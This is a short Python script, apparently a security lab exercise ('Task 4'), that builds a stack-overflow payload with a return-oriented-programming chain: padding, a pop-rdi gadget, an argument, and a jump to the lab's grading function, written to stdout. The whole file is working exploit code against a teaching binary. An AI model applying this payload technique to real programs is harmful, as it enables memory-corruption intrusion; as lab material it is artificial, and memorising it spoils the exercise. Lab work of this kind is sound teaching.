#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct
import os

POP_RDI = 0x4018a3
RET     = 0x4018a4
GRADE   = 0x401677

src  = b"A" * 8
src += struct.pack("<Q", POP_RDI)
src += struct.pack("<Q", 4)
src += struct.pack("<Q", RET)
src += struct.pack("<Q", GRADE)
src  = src.ljust(0x80, b"B")

payload  = src
payload += b"C" * (0x100 - len(payload))
payload += struct.pack("<I", 0xa0)

sys.stdout.buffer.write(payload)
